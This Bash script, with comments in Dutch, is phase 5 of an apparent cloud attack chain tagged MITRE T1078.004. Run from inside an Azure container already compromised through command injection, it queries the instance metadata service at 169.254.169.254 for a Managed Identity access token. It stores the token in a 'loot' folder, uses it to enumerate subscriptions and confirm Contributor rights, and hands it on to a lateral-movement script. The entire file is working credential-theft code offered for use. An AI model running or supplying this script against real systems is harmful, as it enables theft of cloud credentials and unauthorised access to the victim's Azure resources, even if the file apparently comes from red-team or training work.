#!/usr/bin/env bash
# ============================================================
# Fase 5 — IMDS: Managed Identity access-token ophalen
# MITRE: T1078.004 (Valid Accounts: Cloud Accounts)
# TACTIC: Credential Access / Lateral Movement
# ============================================================
# Wat dit script doet:
#   - Verbinding maken met de kwetsbare container via RCE of web shell
#     (verkregen via command injection / RCE in fase 1)
#   - Azure Instance Metadata Service (IMDS) bevragen
#   - Managed Identity token ophalen voor Azure Resource Manager
#   - Token opslaan voor gebruik in de volgende fasen
#
# GEBRUIK: Uitvoeren VANUIT de container (na RCE via command injection)
# IMDS is alleen bereikbaar van binnenuit de Azure-resource (169.254.169.254)

set -euo pipefail

RESOURCE="${1:-https://management.azure.com/}"
LOOT_DIR="$(dirname "$0")/../loot"
mkdir -p "$LOOT_DIR"

echo "==> Fase 5: IMDS token-ophaling (Managed Identity)"
echo "    MITRE: T1078.004 — Cloud Accounts"
echo ""

# --- Token ophalen van Azure IMDS ---
echo "==> Azure IMDS bevragen op 169.254.169.254..."
TOKEN_RESPONSE=$(curl -sf \
    -H "Metadata: true" \
    "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=${RESOURCE}")

if [ -z "$TOKEN_RESPONSE" ]; then
    echo "FOUT: Geen antwoord van IMDS — script draait mogelijk niet in Azure."
    exit 1
fi

ACCESS_TOKEN=$(echo "$TOKEN_RESPONSE" | python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])")
EXPIRES_ON=$(echo "$TOKEN_RESPONSE" | python3 -c "import sys,json; print(json.load(sys.stdin)['expires_on'])")
CLIENT_ID=$(echo "$TOKEN_RESPONSE" | python3 -c "import sys,json; print(json.load(sys.stdin).get('client_id','onbekend'))")

echo "    Token ontvangen!"
echo "    Client ID:  $CLIENT_ID"
echo "    Verloopt:   $(date -d @$EXPIRES_ON 2>/dev/null || echo $EXPIRES_ON)"
echo "    Token (eerste 50 tekens): ${ACCESS_TOKEN:0:50}..."

# Token opslaan
echo "$ACCESS_TOKEN" > "$LOOT_DIR/managed_identity_token.txt"
echo "    Opgeslagen: $LOOT_DIR/managed_identity_token.txt"

echo ""
echo "==> Subscriptie-info ophalen met token (verificatie Contributor-rechten)..."
curl -sf \
    -H "Authorization: Bearer $ACCESS_TOKEN" \
    "https://management.azure.com/subscriptions?api-version=2022-12-01" \
    | python3 -c "
import sys, json
data = json.load(sys.stdin)
for sub in data.get('value', []):
    print(f'  Subscription: {sub[\"displayName\"]} ({sub[\"subscriptionId\"]})')
"

echo ""
echo "==> Volgende stap: gebruik het token in 06_lateral_movement.sh"
echo "    export ARM_TOKEN=\$(cat $LOOT_DIR/managed_identity_token.txt)"
